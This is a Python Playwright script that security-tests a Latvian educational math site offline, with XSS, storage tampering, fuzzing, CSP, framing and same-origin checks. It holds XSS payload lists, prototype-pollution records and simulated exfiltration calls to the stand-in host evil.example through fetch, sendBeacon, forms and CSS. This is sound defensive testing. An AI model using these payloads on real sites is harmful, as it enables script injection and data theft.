#!/usr/bin/env python3
"""Uzbrukumu un izturības testi Parabolas darbnīcai un Matricu darbnīcai.

Testi darbina lokālo faila kopiju Chrome bez ekrāna. Visi tīkla pieprasījumi
tiek pārtverti: lapas tiek pasniegtas imitētā adresē
https://gintskalns.github.io/parabolas-darbnica/, un neviens pieprasījums
(arī Umami statistika) neatstāj datoru.

Lietošana (no repozitorija saknes):
    pip install playwright
    python3 security-tests/run_attacks.py [--chrome /ceļš/uz/chrome]

Rezultāti: security-tests/results/results.json un kopsavilkums konsolē.
"""
import argparse
import asyncio
import json
import pathlib
import time

from playwright.async_api import async_playwright

ROOT = pathlib.Path(__file__).resolve().parent.parent
OUT = pathlib.Path(__file__).resolve().parent / 'results'
ORIGIN = 'https://gintskalns.github.io'
PARABOLA = ORIGIN + '/parabolas-darbnica/'
MATRIX = ORIGIN + '/parabolas-darbnica/matricu-darbnica/'
EVIL = 'https://evil.example'

PAGES = {
    PARABOLA: ROOT / 'index.html',
    PARABOLA + 'index.html': ROOT / 'index.html',
    MATRIX: ROOT / 'matricu-darbnica' / 'index.html',
    MATRIX + 'index.html': ROOT / 'matricu-darbnica' / 'index.html',
}

FRAME_PAGE = f'''<!doctype html><title>Svešs rāmis</title>
<p>Svešā lapa ar neredzamu rāmi</p>
<iframe id="victim" src="{PARABOLA}" style="width:900px;height:700px;opacity:0.1"></iframe>'''

INIT = r'''
window.__xss = 0;
window.__csp = [];
document.addEventListener('securitypolicyviolation', e => {
  window.__csp.push({directive: e.effectiveDirective || e.violatedDirective,
                     blocked: String(e.blockedURI || ''), sample: String(e.sample || '').slice(0, 80)});
});
'''

SCAN = r'''() => {
  const bad = [];
  for (const el of document.querySelectorAll('*')) {
    for (const a of el.attributes) {
      const n = a.name.toLowerCase();
      if (n.startsWith('on')) bad.push(el.tagName + '[' + n + ']');
      else if (['href','src','action','formaction','xlink:href','srcdoc'].includes(n) && /javascript:|<script/i.test(a.value)) bad.push(el.tagName + '[' + n + ']');
      else if (n !== 'value' && a.value.includes('XSSMARK')) bad.push('reflected:' + el.tagName + '[' + n + ']');
    }
    if (['SCRIPT','IFRAME','OBJECT','EMBED','BASE','LINK','STYLE','FRAME'].includes(el.tagName)) bad.push(el.tagName);
  }
  return {bad, xss: window.__xss, csp: window.__csp.slice(), polluted: ({}).polluted !== undefined || Object.prototype.hasOwnProperty('polluted')};
}'''

XSS_PAYLOADS = [
    '<img src=x onerror="window.__xss=1">XSSMARK',
    '"><svg onload="window.__xss=2">XSSMARK',
    "'><script>window.__xss=3</script>XSSMARK",
    '</textarea><script>window.__xss=4</script>XSSMARK',
    'javascript:window.__xss=5//XSSMARK',
    '<a href="javascript:window.__xss=6">XSSMARK</a>',
    '<iframe srcdoc="<script>parent.__xss=7</script>">XSSMARK',
    '{{constructor.constructor("window.__xss=8")()}}XSSMARK',
    '${window.__xss=9}XSSMARK',
    '<math><mtext><table><mglyph><style><img src=x onerror="window.__xss=10">XSSMARK',
    '<style>@import "https://evil.example/x.css";</style>XSSMARK',
    '<base href="https://evil.example/">XSSMARK',
    '1;2<img src=x onerror="window.__xss=11">XSSMARK',
]
ODD_INPUTS = [
    '__proto__', 'constructor', 'toString', 'hasOwnProperty',
    '‮2;1', '​1;​2', '1\u0000;2', '１；２', '١;٢', '\U0001d7cf;\U0001d7d0',
    '\ud800', 'Infinity', '-Infinity', 'NaN', '-0', '1e-400', '1e400', '0x10', '1_000', '0b11', '1e', '.', ',', ';;;;',
    '−−1', '1;2;', ' 1 ; 2 ', '+1;+2', '1e0;2e0', '001;002',
]
LONG_INPUTS = ['A' * 5000, '9' * 100000, '1;' * 50000]
PRACTICE_FIELDS = ['practice-answer', 'practice-notes', 'student-discriminant', 'vertex-practice-x', 'vertex-practice-y']


class Run:
    def __init__(self):
        self.results = {}
        self.requests = []      # visi pārtvertie ārējie pieprasījumi
        self.page_errors = []

    def add(self, group, item):
        self.results.setdefault(group, []).append(item)


async def route(run, r):
    url = r.request.url
    clean = url.split('#')[0].split('?')[0]
    if clean in PAGES:
        await r.fulfill(status=200, content_type='text/html; charset=utf-8', body=PAGES[clean].read_bytes())
    elif clean == EVIL + '/frame.html':
        await r.fulfill(status=200, content_type='text/html; charset=utf-8', body=FRAME_PAGE)
    else:
        run.requests.append({'method': r.request.method, 'url': url, 'body': (r.request.post_data or '')[:2000]})
        await r.fulfill(status=204, body='')


async def new_page(run, ctx, label):
    page = await ctx.new_page()
    page.on('pageerror', lambda e: run.page_errors.append({'where': label, 'error': str(e)[:300]}))
    page.on('dialog', lambda d: (run.add('dialogs', {'where': label, 'message': d.message}), asyncio.ensure_future(d.dismiss())))
    return page


async def scan(page):
    return await page.evaluate(SCAN)


def diff(after, base):
    rest = list(after['bad'])
    for b in base['bad']:
        if b in rest:
            rest.remove(b)
    return {'new_dangerous_dom': rest, 'executed': after['xss'], 'csp_violations': after['csp'], 'prototype_polluted': after['polluted']}


async def set_value(page, element_id, value):
    # Iestata vērtību tieši caur DOM, apejot maxlength, kā to darītu uzbrucējs.
    return await page.evaluate('''([id, v]) => {
        const el = document.getElementById(id);
        if (!el || el.offsetParent === null) return false;
        el.value = v;
        el.dispatchEvent(new Event('input', {bubbles: true}));
        el.dispatchEvent(new Event('change', {bubbles: true}));
        return true; }''', [element_id, value])


async def click(page, element_id):
    return await page.evaluate('''id => { const el = document.getElementById(id);
        if (!el || el.disabled || el.offsetParent === null) return false; el.click(); return true; }''', element_id)


# ---------- A. Injekcijas vingrinājumu laukos ----------
async def test_practice_injection(run, ctx):
    for mode in ['roots', 'point', 'answer']:
        for payload in XSS_PAYLOADS + ODD_INPUTS + LONG_INPUTS:
            page = await new_page(run, ctx, f'practice:{mode}')
            await page.goto(PARABOLA)
            await page.evaluate('localStorage.clear()')
            await page.reload()
            if mode == 'point':
                await page.select_option('#practice-type', 'point')
            if mode == 'answer':
                await click(page, 'show-answer-only')
            # Atveram tikai redzamās sadaļas, kā to var izdarīt skolēns.
            await page.evaluate('''() => { for (let changed = true; changed;) { changed = false;
                for (const d of document.querySelectorAll('#practice-view details'))
                  if (!d.open && d.offsetParent !== null) { d.open = true; changed = true; } } }''')
            base = await scan(page)
            filled = [f for f in PRACTICE_FIELDS if await set_value(page, f, payload)]
            t0 = time.perf_counter()
            await click(page, 'practice-check')
            check_ms = round((time.perf_counter() - t0) * 1000)
            stage_check = diff(await scan(page), base)
            await click(page, 'save-work')
            stage_save = diff(await scan(page), base)
            await page.reload()
            base2 = await scan(page)
            await page.evaluate('''() => { const d = document.getElementById('notebook'); if (d) d.open = true;
                d?.dispatchEvent(new Event('toggle')); }''')
            await page.wait_for_timeout(50)
            restored = await page.evaluate('''() => { const b = document.querySelector('#work-list button');
                if (!b) return false; b.click(); return true; }''')
            stage_reload = diff(await scan(page), base2)
            feedback = (await page.text_content('#practice-feedback') or '').strip()[:120]
            run.add('A_practice_injection', {
                'mode': mode, 'payload': payload[:80], 'payload_len': len(payload), 'fields': filled,
                'check_ms': check_ms, 'feedback': feedback, 'restored_from_notebook': restored,
                'after_check': stage_check, 'after_save': stage_save, 'after_reload': stage_reload})
            await page.close()


# ---------- B. Injekcijas izpētes laukos ----------
async def test_explorer_injection(run, ctx):
    page = await new_page(run, ctx, 'explorer')
    await page.goto(PARABOLA)
    await click(page, 'show-explorer')
    base = await scan(page)
    for payload in XSS_PAYLOADS + ODD_INPUTS + LONG_INPUTS:
        await set_value(page, 'student-formula', payload)
        await page.evaluate("document.getElementById('formula-entry').requestSubmit()")
        f_feedback = (await page.text_content('#formula-feedback') or '').strip()[:120]
        await page.click('.family-picker button[value=hyperbola]')
        await set_value(page, 'k', payload)
        k_status = (await page.text_content('#k-status') or '').strip()[:120]
        await page.click('.family-picker button[value=parabola]')
        run.add('B_explorer_injection', {'payload': payload[:80], 'formula_feedback': f_feedback,
                                         'k_status': k_status, 'result': diff(await scan(page), base)})
    await page.close()


async def clean_baseline(run, ctx, url):
    page = await new_page(run, ctx, 'baseline')
    await page.goto(url)
    await page.wait_for_timeout(100)
    b = await scan(page)
    await page.close()
    return b


# ---------- C. Injekcijas adresē ----------
async def test_url_injection(run, ctx):
    bases = {PARABOLA: await clean_baseline(run, ctx, PARABOLA), MATRIX: await clean_baseline(run, ctx, MATRIX)}
    urls = [
        PARABOLA + '?analytics=<img src=x onerror="window.__xss=1">XSSMARK',
        PARABOLA + '?analytics=settings&x="><svg onload=window.__xss=2>',
        PARABOLA + '#<img src=x onerror="window.__xss=3">XSSMARK',
        PARABOLA + '#javascript:window.__xss=4',
        PARABOLA + '?analytics=off&analytics=on',
        PARABOLA + '?' + 'a' * 100000,
        MATRIX + '#<img src=x onerror="window.__xss=5">XSSMARK',
    ]
    for url in urls:
        page = await new_page(run, ctx, 'url')
        await page.goto(url)
        await page.wait_for_timeout(200)
        base = bases[MATRIX] if url.startswith(MATRIX) else bases[PARABOLA]
        run.add('C_url_injection', {'url': url[:120], 'result': diff(await scan(page), base)})
        await page.close()


# ---------- D. Viltoti dati pārlūka krātuvē ----------
def record(**over):
    r = {'kind': 'saved', 'coefficients': [1, -3, 2], 'notes': 'n', 'answer': '1;2', 'noRoots': False,
         'status': 'idle', 'time': 1764720000000}
    r.update(over)
    return r


async def test_storage_tampering(run, ctx):
    base = await clean_baseline(run, ctx, PARABOLA)
    pfx = 'parabolas-darbnica.learning.v1.'
    rid = 'a' * 32
    xss = '<img src=x onerror="window.__xss=1">XSSMARK'
    cases = {
        'payload_in_notes_and_answer': {pfx + rid: json.dumps(record(notes=xss, answer=xss[:120]))},
        'payload_in_extras': {pfx + rid: json.dumps(record(vertexX=xss[:120], vertexY=xss[:120], discriminant=xss[:120], vertexChecked=True, discriminantChecked=True, rootCount='2'))},
        'proto_pollution_record': {pfx + rid: '{"__proto__":{"polluted":1,"point":[1,2]},"kind":"saved","coefficients":[1,-3,2],"notes":"n","answer":"1;2","noRoots":false,"status":"idle","time":1}'},
        'constructor_pollution': {pfx + rid: json.dumps(record(constructor={'prototype': {'polluted': 1}}))},
        'proto_in_active_pointer': {pfx + 'active': '{"__proto__":{"polluted":1},"id":"' + rid + '","set":[[1,-3,2],[0.5,1,0.5],[2,0,1],[-2,0,2]],"solved":[0,1,2,3]}', pfx + rid: json.dumps(record())},
        'wrong_types': {pfx + rid: json.dumps(record(notes={'x': 1}, answer=[1, 2], noRoots='yes', time='now'))},
        'nan_infinity_coefficients': {pfx + rid: '{"kind":"saved","coefficients":[1,1e999,-1e999],"notes":"n","answer":"1","noRoots":false,"status":"idle","time":1}'},
        'zero_leading_coefficient': {pfx + rid: json.dumps(record(coefficients=[0, 1, 2]))},
        'forged_correct_status': {pfx + rid: json.dumps(record(answer='99;100', status='correct'))},
        'invalid_json': {pfx + rid: '{"kind":"saved",'},
        'deep_nesting': {pfx + rid: '[' * 14000 + ']' * 14000},
        'oversized_record': {pfx + rid: json.dumps(record(notes='x' * 40000))},
        'bad_ids': {pfx + '../../x': json.dumps(record()), pfx + '__proto__': json.dumps(record()), pfx + 'A' * 32: json.dumps(record())},
        'active_pointer_points_to_garbage': {pfx + 'active': '{"id":"' + rid + '","mode":"<img src=x onerror=window.__xss=1>","lastRoots":"__proto__","lastPoint":"constructor","set":"x","pointSet":[[0,0]]}'},
        'solved_slots_out_of_range': {pfx + 'active': '{"set":[[1,-3,2],[0.5,1,0.5],[2,0,1],[-2,0,2]],"solved":[-1,4,99,"0",1.5,1e309]}'},
        'theme_injection': {'parabolas-darbnica.theme': '"><img src=x onerror=window.__xss=1>'},
        'analytics_flag_injection': {'parabolas-darbnica.analytics.off': '<img src=x onerror=window.__xss=1>'},
        'over_record_limit_250': {pfx + f'{i:032x}': json.dumps(record(notes=f'r{i}', time=1764720000000 + i)) for i in range(250)},
    }
    for name, items in cases.items():
        page = await new_page(run, ctx, 'storage:' + name)
        await page.goto(PARABOLA)
        await page.evaluate('''items => { localStorage.clear(); for (const [k, v] of Object.entries(items)) localStorage.setItem(k, v); }''', items)
        errors_before = len(run.page_errors)
        await page.reload()
        await page.wait_for_timeout(100)
        await page.evaluate('''() => { const d = document.getElementById('notebook'); if (d) d.open = true; d?.dispatchEvent(new Event('toggle')); }''')
        await page.wait_for_timeout(50)
        cards = await page.evaluate("document.querySelectorAll('#work-list article').length")
        restored = await page.evaluate("(() => { const b = document.querySelector('#work-list button'); if (!b) return false; b.click(); return true; })()")
        # Vai lapa pēc tam joprojām strādā?
        await page.select_option('#practice-type', 'roots')
        await set_value(page, 'practice-answer', '1;2')
        works = await click(page, 'practice-check')
        fb = (await page.text_content('#practice-feedback') or '').strip()[:80]
        theme = await page.evaluate('document.documentElement.dataset.theme')
        run.add('D_storage_tampering', {'case': name, 'notebook_cards': cards, 'restored_item': restored,
                                        'check_button_works': works, 'feedback_after': fb, 'theme': theme,
                                        'new_page_errors': run.page_errors[errors_before:],
                                        'result': diff(await scan(page), base)})
        await page.close()
    # Pilna krātuve: vai saglabāšana pasaka par kļūdu?
    page = await new_page(run, ctx, 'storage:quota')
    await page.goto(PARABOLA)
    filled = await page.evaluate('''() => { localStorage.clear(); let i = 0; const chunk = 'z'.repeat(500000);
        try { for (;;) { localStorage.setItem('fill' + i, chunk); i++; } } catch { }
        for (const size of [10000, 100, 1]) { try { for (;;) { localStorage.setItem('fills' + i, 'z'.repeat(size)); i++; } } catch { } }
        return i; }''')
    await page.reload()
    await set_value(page, 'practice-notes', 'pieraksts')
    await set_value(page, 'practice-answer', '1;2')
    await click(page, 'practice-check')
    await click(page, 'save-work')
    warn = (await page.text_content('#storage-warning') or '').strip()
    persisted = await page.evaluate("Object.keys(localStorage).filter(k => k.startsWith('parabolas-darbnica.learning')).length")
    run.add('D_storage_tampering', {'case': 'storage_full', 'filler_items': filled, 'storage_warning': warn,
                                    'learning_keys_persisted': persisted,
                                    'result': diff(await scan(page), base)})
    await page.evaluate('localStorage.clear()')
    await page.close()


# ---------- E. Pārslodze un ekstrēmas vērtības ----------
async def timed_submit(page, element_id, value):
    return await page.evaluate('''async ([id, v]) => {
        const el = document.getElementById(id); el.value = v; el.dispatchEvent(new Event('input', {bubbles: true}));
        const t = performance.now(); document.getElementById('formula-entry').requestSubmit();
        const sync = performance.now() - t;
        await new Promise(r => requestAnimationFrame(() => requestAnimationFrame(r)));
        return {sync_ms: Math.round(sync), total_ms: Math.round(performance.now() - t),
                feedback: document.getElementById('formula-feedback').textContent.slice(0, 100)}; }''', [element_id, value])


async def test_stress(run, ctx):
    page = await new_page(run, ctx, 'stress')
    await page.goto(PARABOLA)
    await click(page, 'show-explorer')
    formulas = {
        'max_terms_degree_99': 'x^99+' * 101 + '1',
        'redos_whitespace_512': '+' + ' ' * 510 + '!',
        'redos_whitespace_100k': '+' + ' ' * 100000 + '!',
        'redos_space_x_512': '1' + ' ' * 255 + 'x' + ' ' * 254 + '!',
        'many_terms_100k': '+1' * 50000,
        'huge_coefficients': '9' * 160 + 'x^99+' + '9' * 160 + 'x^98-' + '9' * 160,
        'tiny_exponents': '1e-400x^2',
        'mixed_extremes': '9' * 160 + 'x^99+1',
        'hyperbola_huge_k': '9' * 160 + '/x',
        'hyperbola_tiny_k': '0.' + '0' * 150 + '1/x',
    }
    for name, f in formulas.items():
        r = await timed_submit(page, 'student-formula', f)
        r.update({'case': name, 'length': len(f)})
        run.add('E_stress_formula', r)
    # Koeficientu ekstrēmi
    for field in ['a', 'b', 'c']:
        for v in ['1e308', '-1e308', '1e-320', '0', '-0', '123456789012345678901234567890']:
            await click(page, 'coefficient-reset')
            await page.click('.family-picker button[value=parabola]')
            await page.fill('#' + field, v)
            await page.dispatch_event('#' + field, 'change')
            await page.wait_for_timeout(30)
            shown = await page.evaluate("['vertex','roots','discriminant','global-extremum'].map(id => (document.getElementById(id)?.textContent || '').trim()).join(' | ')")
            run.add('E_stress_coefficients', {'field': field, 'value': v, 'shown': shown[:200],
                                              'nan_or_inf_visible': any(s in shown for s in ['NaN', 'Infinity', 'undefined'])})
    # Tuvināšana un pārvietošana tūkstoš reižu
    t = time.perf_counter()
    errors_before = len(run.page_errors)
    stress = await page.evaluate('''() => { const ids = ['zoom-in','zoom-out','pan-left','pan-right','pan-up','pan-down'];
        let clicks = 0; for (let i = 0; i < 400; i++) { const b = document.getElementById('zoom-in'); if (!b.disabled) { b.click(); clicks++; } }
        const zoomedIn = document.getElementById('scales')?.textContent.slice(0, 80);
        for (let i = 0; i < 800; i++) { const b = document.getElementById('zoom-out'); if (!b.disabled) { b.click(); clicks++; } }
        const zoomedOut = document.getElementById('scales')?.textContent.slice(0, 80);
        for (let i = 0; i < 2000; i++) { const b = document.getElementById(ids[2 + i % 4]); if (!b.disabled) { b.click(); clicks++; } }
        return {clicks, zoomedIn, zoomedOut}; }''')
    stress['ms'] = round((time.perf_counter() - t) * 1000)
    stress['new_page_errors'] = run.page_errors[errors_before:]
    run.add('E_stress_zoom_pan', stress)
    # Animācijas un ātra režīmu pārslēgšana
    errors_before = len(run.page_errors)
    await click(page, 'coefficient-reset')
    await click(page, 'coefficient-animation')
    await click(page, 'point-animation')
    for i in range(150):
        await page.evaluate('''i => { const ids = ['show-practice','show-answer-only','show-explorer'];
            document.getElementById(ids[i % 3]).click();
            const fam = ['parabola','hyperbola','polynomial'][i % 3];
            document.querySelector('.family-picker button[value=' + fam + ']')?.click(); }''', i)
    await page.wait_for_timeout(500)
    run.add('E_stress_toggle', {'switches': 150, 'new_page_errors': run.page_errors[errors_before:]})
    await page.close()

    # Ļoti garas atbildes vingrinājumā (apejot maxlength)
    page = await new_page(run, ctx, 'stress-answer')
    await page.goto(PARABOLA)
    for name, v in {'answer_1M_digits': '9' * 1000000, 'answer_200k_tokens': '1;' * 199999 + '1',
                    'notes_1M': 'n' * 1000000}.items():
        field = 'practice-notes' if name.startswith('notes') else 'practice-answer'
        r = await page.evaluate('''([id, v]) => { const el = document.getElementById(id); el.value = v;
            el.dispatchEvent(new Event('input', {bubbles: true}));
            const t = performance.now(); document.getElementById('practice-check').click();
            document.getElementById('save-work').click();
            return {ms: Math.round(performance.now() - t), feedback: document.getElementById('practice-feedback').textContent.slice(0, 80),
                    stored_bytes: Object.keys(localStorage).reduce((s, k) => s + localStorage.getItem(k).length, 0)}; }''', [field, v])
        await page.reload()
        r['notes_after_reload_len'] = len(await page.input_value('#practice-notes'))
        r['case'] = name
        run.add('E_stress_answer', r)
    await page.close()


# ---------- F. Parseru fuzzing lapas iekšienē ----------
FUZZ_JS = r'''(iterations) => {
  let seed = 20261203;
  const rnd = () => { seed |= 0; seed = seed + 0x6D2B79F5 | 0; let t = Math.imul(seed ^ seed >>> 15, 1 | seed);
    t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; };
  const pick = a => a[Math.floor(rnd() * a.length)];
  const alphabet = [...'0123456789+-.,;eExX^/ ', '−', '²', '³', '\t', '\n', 'a', 'y', '=', '(', ')', '*',
                    '１', '٣', '𝟏', '‮', '\u0000', '\ud800', '​'];
  const randStr = (max) => Array.from({length: Math.floor(rnd() * max)}, () => pick(alphabet)).join('');
  const out = {unexpected: [], slow: [], counts: {}, false_accepts: [], false_rejects: [], max_ms: {}};
  const expectedError = e => (e instanceof RangeError || e instanceof Error) && !(e instanceof TypeError) && !(e instanceof ReferenceError) && !(e instanceof SyntaxError);
  const timed = (name, fn, input) => {
    const t = performance.now();
    try { fn(); out.counts[name + ':ok'] = (out.counts[name + ':ok'] || 0) + 1; }
    catch (e) {
      out.counts[name + ':error'] = (out.counts[name + ':error'] || 0) + 1;
      if (!expectedError(e) || name.startsWith('assess')) out.unexpected.push({name, input: String(input).slice(0, 60), error: String(e).slice(0, 120)});
    }
    const ms = performance.now() - t;
    out.max_ms[name] = Math.max(out.max_ms[name] || 0, Math.round(ms * 100) / 100);
    if (ms > 50) out.slow.push({name, input: String(input).slice(0, 60), ms: Math.round(ms)});
  };
  const ex = practiceExercise(['1', '-3', '2']);
  for (let i = 0; i < iterations; i++) {
    const s = randStr(40);
    timed('parseDecimal', () => parseDecimal(s), s);
    timed('parsePracticeNumber', () => parsePracticeNumber(s), s);
    timed('readPolynomial', () => readPolynomial(s), s);
    if (s.includes('/')) timed('readHyperbolaFormula', () => readHyperbolaFormula(s), s);
    timed('assessAnswer', () => assessAnswer(ex.roots, s, false), s);
    timed('assessPoint', () => assessPoint([2, 3], s), s);
    timed('assessVertex', () => assessVertex(ex, s, randStr(10)), s);
    timed('assessDiscriminant', () => assessDiscriminant(ex, s, pick(['', '0', '1', '2'])), s);
  }
  // Strukturēti, gandrīz derīgi ievadi, lai sasniegtu dziļākos koda ceļus.
  const digits = n => Array.from({length: n}, () => pick([...'0123456789'])).join('');
  const decimal = () => pick(['', '-', '+', '−']) + digits(1 + Math.floor(rnd() * 170)) +
    (rnd() < 0.5 ? '.' + digits(Math.floor(rnd() * 20)) : '') + (rnd() < 0.3 ? 'e' + pick(['', '-', '+']) + digits(1 + Math.floor(rnd() * 4)) : '');
  const term = () => decimal().replace('−', '-') + (rnd() < 0.7 ? 'x' + (rnd() < 0.7 ? '^' + Math.floor(rnd() * 120) : '') : '');
  for (let i = 0; i < iterations / 4; i++) {
    const d = decimal();
    timed('parseDecimal', () => parseDecimal(d), d);
    timed('assessAnswer', () => assessAnswer(ex.roots, d + ';' + decimal(), false), d);
    const poly = Array.from({length: 1 + Math.floor(rnd() * 6)}, term).join(pick(['+', '-', ' + ', ' - ']));
    timed('readPolynomial', () => readPolynomial(poly), poly);
  }
  // Atbilžu pārbaudes apiešana: mutācijas ap pareizo atbildi ar neatkarīgu atsauces pārbaudi.
  const refNumber = tok => { const t = tok.trim().replace(/^−/, '-').replace(',', '.');
    return /^[+-]?(\d+\.?\d*|\.\d+)(e[+-]?\d+)?$/i.test(t) ? Number(t) : NaN; };
  const refCorrect = (roots, ans) => { const toks = ans.split(';');
    if (toks.length !== roots.length) return false; const vals = toks.map(refNumber);
    if (vals.some(Number.isNaN)) return false;
    return roots.every(r => vals.some(v => v === Number(r))) && vals.every(v => roots.some(r => Number(r) === v)); };
  const mutations = [
    r => r.join(';'), r => r.slice().reverse().join(' ; '), r => r.map(x => String(x).replace('.', ',')).join(';'),
    r => r.map(x => x + '0').join(';'), r => r.map(x => '+' + x).join(';'), r => r.map(x => x + 'e0').join(';'),
    r => r.map(x => '00' + x).join(';'), r => r.join(';') + ';' + r[0], r => r.map(x => -x).join(';'),
    r => r.map(x => x + '.00000000000000000001').join(';'), r => r.map(x => String(x).replace('-', '−')).join(';'),
    r => r.map(x => 'x=' + x).join(';'), r => r.join(','), r => r.join(' '), r => r.map(x => x * 10 + 'e-1').join(';'),
    r => r.map(x => String(x).split('').join('​')).join(';'),
  ];
  for (let i = 0; i < 400; i++) {
    const set = newParabolas();
    for (const c of set) {
      const e = practiceExercise(c.map(String));
      if (!e.roots.length) continue;
      for (const m of mutations) {
        const ans = m(e.roots);
        const app = assessAnswer(e.roots, ans, false).status === 'correct';
        const ref = refCorrect(e.roots, ans);
        if (app && !ref && out.false_accepts.length < 20) out.false_accepts.push({roots: e.roots, ans});
        if (!app && ref && !/[0-9]{17,}/.test(ans) && out.false_rejects.length < 20) out.false_rejects.push({roots: e.roots, ans});
      }
    }
  }
  return out;
}'''


async def test_fuzz(run, ctx):
    page = await new_page(run, ctx, 'fuzz')
    await page.goto(PARABOLA)
    t = time.perf_counter()
    r = await page.evaluate(FUZZ_JS, 20000)
    r['seconds'] = round(time.perf_counter() - t, 1)
    run.add('F_fuzz', r)
    await page.close()


# ---------- G. Aizsardzības slānis: ko CSP aptur, ja injekcija tomēr notiktu ----------
SIMULATED_INJECTION = r'''async () => {
  const results = {};
  const add = (html) => { const d = document.createElement('div'); d.innerHTML = html; document.body.append(d); };
  add('<img src="x" onerror="window.__xss=\'img-onerror\'">');
  const s = document.createElement('script'); s.textContent = "window.__xss='inline-script'"; document.body.append(s);
  add('<a id="jslink" href="javascript:window.__xss=\'js-url\'">x</a>'); document.getElementById('jslink').click();
  add('<iframe srcdoc="<script>parent.__xss=\'srcdoc\'</script>"></iframe>');
  add('<div style="width:5px;height:5px;background:url(https://evil.example/css-leak)"></div>');
  add('<link rel="stylesheet" href="https://evil.example/x.css">');
  add('<base href="https://evil.example/">');
  add('<form id="f1" action="https://evil.example/form"><input name="q" value="secret"></form>');
  try { document.getElementById('f1').submit(); } catch (e) { results.form = String(e); }
  try { await fetch('https://evil.example/fetch'); results.fetch = 'allowed'; } catch (e) { results.fetch = 'blocked'; }
  try { results.beacon = navigator.sendBeacon('https://evil.example/beacon', 'x') ? 'queued' : 'refused'; } catch (e) { results.beacon = 'blocked'; }
  const img = new Image(); img.src = 'https://evil.example/pixel';
  try { const w = new Worker('data:text/javascript,postMessage(1)'); results.worker = 'created'; } catch (e) { results.worker = 'blocked'; }
  await new Promise(r => setTimeout(r, 800));
  results.xss = window.__xss; results.csp = window.__csp.map(v => v.directive + ' ' + v.blocked);
  return results;
}'''


async def test_eval_under_csp(run, ctx):
    # page.evaluate darbojas caur DevTools un CSP to neierobežo, tāpēc eval pārbaudām ar lapas pašas skriptu,
    # kuram ir tāda pati CSP kā lapai, tikai cits atļautā skripta jaucējkods.
    import base64, hashlib, re
    for name, path in [('parabola', ROOT / 'index.html')]:
        html = path.read_text(encoding='utf-8')
        csp = re.search(r'http-equiv="Content-Security-Policy" content="([^"]+)"', html).group(1)
        code = ("try{eval('1');document.title='EVAL_ALLOWED'}catch(e){document.title='EVAL_BLOCKED'}"
                "try{new Function('return 1')();document.title+=' FN_ALLOWED'}catch(e){document.title+=' FN_BLOCKED'}")
        digest = base64.b64encode(hashlib.sha256(code.encode()).digest()).decode()
        test_csp = re.sub(r"script-src [^;]+", f"script-src 'sha256-{digest}'", csp)
        url = PARABOLA + 'eval-test.html'
        page = await new_page(run, ctx, 'eval')
        async def serve(r):
            await r.fulfill(status=200, content_type='text/html; charset=utf-8',
                            body=f'<!doctype html><meta http-equiv="Content-Security-Policy" content="{test_csp}"><title>t</title><script>{code}</script>')
        await page.route(url, serve)
        await page.goto(url)
        await page.wait_for_timeout(100)
        run.add('G_eval_under_csp', {'page': name, 'result': await page.title()})
        await page.close()


async def test_csp_defense(run, ctx):
    for name, url in [('parabola', PARABOLA), ('matrix', MATRIX)]:
        page = await new_page(run, ctx, 'csp:' + name)
        before = len(run.requests)
        await page.goto(url)
        r = await page.evaluate(SIMULATED_INJECTION)
        await page.wait_for_timeout(300)
        r['evil_requests_reached_network_layer'] = [q['url'] for q in run.requests[before:] if 'evil.example' in q['url']]
        r['page'] = name
        run.add('G_csp_defense', r)
        await page.close()


# ---------- H. Ielāde svešā rāmī ----------
async def test_framing(run, ctx):
    page = await new_page(run, ctx, 'framing')
    await page.goto(EVIL + '/frame.html')
    await page.wait_for_timeout(800)
    frame = next((f for f in page.frames if f.url.startswith(PARABOLA)), None)
    title = await frame.title() if frame else None
    run.add('H_framing', {'framed_by_foreign_origin': bool(frame and title), 'framed_title': title})
    await page.close()


# ---------- I. Kopīgā izcelsme ----------
async def test_same_origin(run, ctx):
    page = await new_page(run, ctx, 'same-origin')
    await page.goto(PARABOLA)
    await page.evaluate('localStorage.clear()')
    await page.reload()
    await set_value(page, 'practice-notes', 'Skolēna pieraksts XSSMARK')
    await set_value(page, 'practice-answer', '1;2')
    await click(page, 'practice-check')
    await click(page, 'save-work')
    await page.goto(MATRIX)
    seen = await page.evaluate("Object.keys(localStorage).filter(k => k.startsWith('parabolas-darbnica')).map(k => k + ' = ' + localStorage.getItem(k).slice(0, 80))")
    run.add('I_same_origin', {'matrix_page_can_read_parabola_storage': any('XSSMARK' in s for s in seen), 'sample': seen[:3]})
    await page.close()


# ---------- K. Statiskās pārbaudes ----------
def static_checks():
    import re
    out = []
    for path in [ROOT / 'index.html', ROOT / 'matricu-darbnica' / 'index.html']:
        html = path.read_text(encoding='utf-8')
        out.append({
            'file': str(path.relative_to(ROOT)),
            'has_csp': 'Content-Security-Policy' in html,
            'external_resources': sorted(set(re.findall(r'(?:src|href)\s*=\s*"(https?://[^"]+)"', html)))[:10],
            'target_blank_links': len(re.findall(r'target="_blank"', html)),
            'inline_event_handlers': len(re.findall(r'\son[a-z]+\s*=\s*"', html)),
            'innerHTML_like_sinks': len(re.findall(r'innerHTML|outerHTML|insertAdjacentHTML|document\.write', html)),
            'eval_like': len(re.findall(r'\beval\(|new Function\(|setTimeout\(\s*["\']', html)),
        })
    return out


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--chrome', default='/usr/bin/google-chrome')
    ap.add_argument('--only', default='')
    args = ap.parse_args()
    run = Run()
    run.add('K_static', static_checks())
    async with async_playwright() as p:
        browser = await p.chromium.launch(executable_path=args.chrome, args=['--no-sandbox'])
        ctx = await browser.new_context(viewport={'width': 1280, 'height': 900})
        await ctx.add_init_script(INIT)
        await ctx.route('**/*', lambda r: route(run, r))
        tests = [test_practice_injection, test_explorer_injection, test_url_injection, test_storage_tampering,
                 test_stress, test_fuzz, test_eval_under_csp, test_csp_defense, test_framing, test_same_origin]
        for test in tests:
            if args.only and args.only not in test.__name__:
                continue
            t = time.perf_counter()
            await test(run, ctx)
            print(f'{test.__name__}: {time.perf_counter() - t:.1f} s', flush=True)
        await browser.close()
    leaks = [q for q in run.requests if 'umami' in q['url'] and ('XSSMARK' in q['body'] or 'pieraksts' in q['body'].lower())]
    run.results['J_analytics'] = {'umami_requests': sum('umami' in q['url'] for q in run.requests),
                                  'requests_with_student_content': leaks[:5],
                                  'other_hosts': sorted({q['url'].split('/')[2] for q in run.requests})}
    run.results['page_errors'] = run.page_errors
    OUT.mkdir(exist_ok=True)
